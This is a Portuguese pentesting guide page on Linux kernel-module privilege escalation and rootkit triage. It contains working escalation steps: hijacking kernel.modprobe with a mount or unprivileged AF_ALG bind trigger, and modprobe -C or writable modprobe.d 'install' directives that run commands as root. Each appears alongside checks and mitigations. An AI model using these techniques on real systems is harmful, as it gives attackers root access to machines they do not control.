# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>Módulos do kernel e abuso do modprobe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>Configurações incorretas de módulos do kernel e carregamento de módulos

O suporte a módulos do kernel é uma área de alto impacto durante uma análise de escalonamento de privilégios no Linux. Não considere toda mensagem sobre módulos não assinados explorável por si só; use-a para responder a perguntas práticas.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- O usuário atual consegue carregar módulos por meio de `sudo`, de recursos ou de um caminho de auxiliar gravável?
- O carregamento de módulos ainda está habilitado?
- A imposição de assinaturas de módulos está desabilitada?
- Os diretórios de módulos, os arquivos de módulos ou os caminhos de configuração de `modprobe.d` permitem gravação?<sup>[[16]](#references)</sup>
- É possível ler os logs do kernel para confirmar o que aconteceu?

Uma triagem rápida começa com as verificações a seguir sobre o estado dos módulos, as assinaturas, o registro de logs e a árvore de módulos.<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- `modules_disabled=1` significa que os módulos não podem ser carregados nem descarregados, e o valor não pode ser redefinido como `0` até a reinicialização.<sup>[[1]](#references)</sup>
- `module.sig_enforce=1` na linha de comando do kernel ou `CONFIG_MODULE_SIG_FORCE=y` exige módulos validamente assinados; caso contrário, módulos não assinados podem ser carregados e marcar o kernel como comprometido.<sup>[[2]](#references)</sup>
- `dmesg_restrict=0` não impõe restrições ao `dmesg`; quando o valor é `1`, o acesso requer `CAP_SYSLOG`.<sup>[[1]](#references)</sup>
- Caminhos graváveis em `/lib/modules/$(uname -r)/` são perigosos porque o `modprobe` pesquisa essa árvore e os dados de dependências nela ao carregar módulos.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>Carregar um módulo e ler a saída do kernel

Se você tiver autorização legítima para carregar um módulo local, `insmod` insere o arquivo `.ko` exato que você fornecer. A função de inicialização do módulo é executada durante o carregamento, e as mensagens gravadas com `printk()` vão para o buffer de logs do kernel, que normalmente é lido com `dmesg`.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

Um fluxo de trabalho mínimo de análise usa `modinfo` para inspecionar metadados, `insmod` e `rmmod` para carregar e remover um módulo, `lsmod` para confirmar se ele está carregado e `dmesg` para inspecionar os logs do kernel.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

Se `sudo -l` permitir `insmod`, `modprobe` ou um wrapper que os chame, trate isso como crítico: `sudo -l` lista os privilégios do usuário que invoca o comando, e o carregamento de um módulo do kernel requer `CAP_SYS_MODULE`. Consulte [Recursos do Linux](../interesting-files-permissions/linux-capabilities.md#cap_sys_module) para conhecer os caminhos que usam recursos diretamente.<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>`insmod` permitido via sudo

Uma regra de sudo que permite a um usuário executar `insmod` não é comparável a permitir o uso de um auxiliar administrativo comum. O código de inicialização do módulo é executado durante a inserção; portanto, a questão prática da análise é se esse usuário pode escolher ou modificar o módulo carregado.<sup>[[3]](#references)</sup>

O fluxo genérico de análise a seguir repete essas verificações de inspeção, carregamento, estado, logs e remoção para um módulo candidato.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

Se o usuário puder fornecer um arquivo `.ko` arbitrário, a regra deve ser tratada como comprometimento total do sistema em uma avaliação autorizada. Uma prática operacional mais segura é evitar delegar o carregamento de módulos por meio do sudo; se isso for inevitável, restrinja o caminho exato, a propriedade, as permissões, a política de assinatura e o processo de remoção.<sup>[[3]](#references)[[10]](#references)</sup>

Para um padrão inofensivo de compilação de módulos em um laboratório controlado, veja abaixo um código-fonte mínimo e um Makefile; a forma `make -C /lib/modules/$(uname -r)/build M=$PWD` segue o fluxo de trabalho kbuild documentado pelo kernel para módulos externos.<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

Compile e carregue somente em um laboratório autorizado; o kbuild compila o módulo externo, e os comandos de carregamento/remoção chamam as interfaces de módulos do kernel.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>Verificações de abuso de `kernel.modprobe` / `modprobe_path`

`kernel.modprobe` identifica o auxiliar de espaço do usuário que o kernel executa para solicitações de carregamento automático de módulos; esse sysctl afeta o carregamento automático, não a inserção explícita de módulos. Se um invasor puder alterá-lo para um caminho executável gravável e acionar uma solicitação de módulo, esse auxiliar se torna um caminho para execução de código com privilégios. Defini-lo como uma string vazia desativa as solicitações de carregamento automático; se `CONFIG_STATIC_USERMODEHELPER=y`, um valor não vazio é substituído pelo caminho do auxiliar estático compilado no kernel.<sup>[[1]](#references)</sup>

Verifique o caminho atual do auxiliar pela interface sysctl do kernel e inspecione o proprietário e as permissões do destino.<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

Verifique se o sysctl, as regras sudo delegadas ou os recursos do arquivo podem ser manipulados.<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

O padrão a seguir, exclusivo para laboratório, altera o caminho do auxiliar e aciona uma solicitação documentada de carregamento automático de módulo; use-o somente em um sistema isolado e autorizado.<sup>[[1]](#references)</sup>

Nos kernels Linux atuais, não use um executável desconhecido como acionador genérico: o carregamento automático legado de módulos para formatos binários personalizados desconhecidos foi removido no Linux 6.14, enquanto a documentação do kernel identifica um tipo de sistema de arquivos desconhecido como caminho para uma solicitação de carregamento automático de módulo.<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

Em sistemas reforçados, isso deve falhar quando as permissões impedirem gravações não privilegiadas em `kernel.modprobe`, o caminho do auxiliar não for gravável ou o carregamento automático de módulos estiver desativado.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>Acionador de carregamento automático AF_ALG sem privilégios

O acionador de sistema de arquivos acima usa `mount` com privilégios.<sup>[[1]](#references)</sup> Quando há sockets AF_ALG disponíveis, um chamador sem privilégios pode, em vez disso, associar um deles a um tipo deliberadamente inexistente.<sup>[[17]](#references)[[18]](#references)</sup> `alg_bind()` então solicita `algif-<type>` por meio de `request_module()`, que chama o auxiliar de módulo configurado.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Isso continua funcionando após a remoção, no Linux 6.14, do carregamento automático legado de formatos binários desconhecidos de módulos.<sup>[[11]](#references)[[17]](#references)</sup> É esperado que `bind()` falhe, pois o tipo não existe; verifique o efeito colateral do auxiliar, em vez do valor de retorno do socket.<sup>[[17]](#references)[[18]](#references)</sup>

Em um laboratório autorizado, primeiro configure o auxiliar controlado ou a regra `modprobe.d` e, em seguida, acione uma solicitação sem `sudo` ou `CAP_SYS_MODULE`.<sup>[[17]](#references)[[18]](#references)</sup> Python 3.6+ aceita uma tupla de associação AF_ALG `(type, name)`.<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

Esse caminho exige um socket AF_ALG utilizável e um `kernel.modprobe` não vazio.<sup>[[1]](#references)[[18]](#references)</sup> Em kernels com `/proc/sys/crypto/af_alg_restrict`, o valor `2` desativa a criação de sockets AF_ALG; o valor `1` restringe os algoritmos, mas não impede a solicitação de tipo inexistente em `alg_bind()`.<sup>[[18]](#references)[[21]](#references)</sup> Um LSM pode rejeitar a solicitação de módulo antes que o auxiliar seja chamado.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>Configuração `modprobe.d` gravável e `sudo modprobe -C`

Antes de resolver um módulo, `modprobe` lê arquivos `.conf` de diretórios de configuração como `/etc/modprobe.d`, `/run/modprobe.d`, `/usr/local/lib/modprobe.d`, `/usr/lib/modprobe.d` e `/lib/modprobe.d`, em ordem de precedência. Um arquivo com o mesmo nome em um diretório de prioridade mais alta oculta o arquivo de prioridade mais baixa. Mais importante ainda, uma diretiva `install <module> <command>` executa um comando arbitrário do shell **em vez de** inserir esse módulo. Portanto, um caminho de configuração gravável pode se tornar um mecanismo de execução tardia de comandos com as credenciais de um chamador posterior e privilegiado de `modprobe`; a aplicação de assinaturas de módulos do kernel não autentica esse comando de espaço do usuário.<sup>[[16]](#references)</sup>

Audite as permissões de diretórios e arquivos e, em seguida, inspecione a configuração efetiva. `modprobe -n -v` é seguro para revisar a resolução, pois o modo de simulação não insere o módulo nem executa um comando `install`/`remove`. Prefira `modprobe -c` à forma legada `--showconfig`, que a documentação atual do kmod indica que será removida após o kmod 36.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

Uma regra irrestrita do sudo para `modprobe` é explorável mesmo quando arquivos `.ko` arbitrários não passam pela verificação de assinatura: `-C` seleciona um diretório de configuração controlado pelo invasor, a partir do qual o processo iniciado pelo sudo pode executar um comando `install`.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

Se um diretório `modprobe.d` visível ao auxiliar do kernel puder ser gravado, o mesmo [gatilho de carregamento automático do AF_ALG](#unprivileged-af_alg-autoload-trigger) poderá executar imediatamente uma diretiva `install algif-htprobe`, sem esperar que um administrador execute `modprobe`.<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup> Em um laboratório autorizado, coloque um comando inofensivo de criação de marcador em um arquivo `.conf` gravável, confirme a resolução com `modprobe -n -v algif-htprobe` e, em seguida, execute o gatilho acima.<sup>[[8]](#references)[[16]](#references)</sup> `modules_disabled=1` e a imposição de assinaturas de módulos impedem a inserção de módulos, mas não este comando `install` no espaço do usuário; um `kernel.modprobe` vazio ou um caminho AF_ALG bloqueado impede essa rota de carregamento automático.<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

Para mitigar o risco, não conceda acesso irrestrito a argumentos de `modprobe` pelo sudo, mantenha todos os diretórios de configuração pertencentes ao root e sem permissão de gravação, e revise diretivas `install`/`remove` inesperadas. Quando um fluxo administrativo confiável precisar ignorar essas diretivas para um módulo, `modprobe --ignore-install` as ignora para o módulo especificado, mas as dependências ainda podem ter seus próprios comandos.<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>Revisão de diretórios `/lib/modules` graváveis

Diretórios de módulos graváveis podem permitir a substituição de módulos, a instalação de módulos maliciosos ou o abuso do carregamento automático, dependendo de como `modprobe` for invocado posteriormente; `modprobe` pesquisa `/lib/modules/$(uname -r)` e usa os dados de dependências ao resolver módulos.<sup>[[8]](#references)</sup>

Revise os arquivos de módulos graváveis e os metadados de dependências/aliases na árvore de módulos da versão ativa do kernel.<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

Se encontrar conteúdo de módulo gravável, verifique como `modprobe` resolve as dependências e como `modinfo` apresenta os metadados do módulo.<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

Observações de defesa:

- Mantenha `/lib/modules` pertencente a `root:root` e sem permissão de gravação para usuários.<sup>[[8]](#references)</sup>
- Defina `kernel.modules_disabled=1` após a inicialização, quando isso for operacionalmente possível.<sup>[[1]](#references)</sup>
- Imponha a assinatura de módulos nos sistemas que exigem módulos carregáveis.<sup>[[2]](#references)</sup>
- Monitore gravações em `/proc/sys/kernel/modprobe`, `/lib/modules` e nos diretórios de configuração `modprobe.d`, além de execuções inesperadas de `insmod`/`modprobe`.<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>Triagem de rootkits baseados em módulos

Um módulo malicioso pode interceptar chamadas de sistema, visões do VFS ou de `/proc`, caminhos de rede ou verificações de credenciais para ocultar processos e arquivos, redirecionar tráfego ou interceptar segredos. Ele também pode remover a si próprio da lista de módulos exibida por `lsmod`. A persistência pode vir de aliases ou regras de instalação em `modprobe.d`, de `/etc/modules-load.d`, de uma unidade do systemd, do conteúdo do initramfs ou da substituição de um arquivo `.ko` legítimo. Uma saída normal de `lsmod` é uma evidência útil, mas um comprometimento no nível do kernel pode tornar pouco confiáveis as listas fornecidas pelo kernel. Correlacione os módulos carregados, os arquivos em disco, a configuração de inicialização, os registros de carregamento de módulos e a telemetria externa confiável.

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

Revise nomes, caminhos, dependências, assinaturas e tempos de carregamento inesperados dos módulos. Mensagens sobre taint do kernel e módulos não assinados são pistas, não provas da existência de um rootkit. Se houver suspeita de um rootkit, colete evidências a partir de uma imagem confiável ou de um ambiente de recuperação antes de confiar na saída do kernel em execução. A página de [avaliação de vulnerabilidades do kernel](kernel-vulnerability-assessment.md) aborda a exposição da configuração e do diagnóstico, incluindo tracefs e objetos BPF fixados.



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Documentação de /proc/sys/kernel/ — Documentação do kernel Linux](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [Recurso de assinatura de módulos do kernel — Documentação do kernel Linux](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — página de manual do Linux](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — página de manual do Linux](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [Noções básicas sobre drivers — Documentação do kernel Linux](https://docs.kernel.org/driver-api/basics.html)
- [6] [Registro de mensagens com printk — Documentação do kernel Linux](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [Compilação de módulos externos — Documentação do kernel Linux](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — página de manual do Linux](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — página de manual do Linux](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — página de manual do Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] [Mesclagem da tag 'execve-v6.14-rc1' — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — página de manual do Linux](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — página de manual do Linux](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — página de manual do Linux](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — página de manual do Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — página de manual do Linux](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [Ressuscitando a técnica modprobe_path: superando o patch de search_binary_handler() — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [Vinculação de AF_ALG e solicitação de módulo — código-fonte do kernel Linux](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [Invocação do auxiliar de módulo — código-fonte do kernel Linux](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — documentação do Python](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — documentação do kernel Linux](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
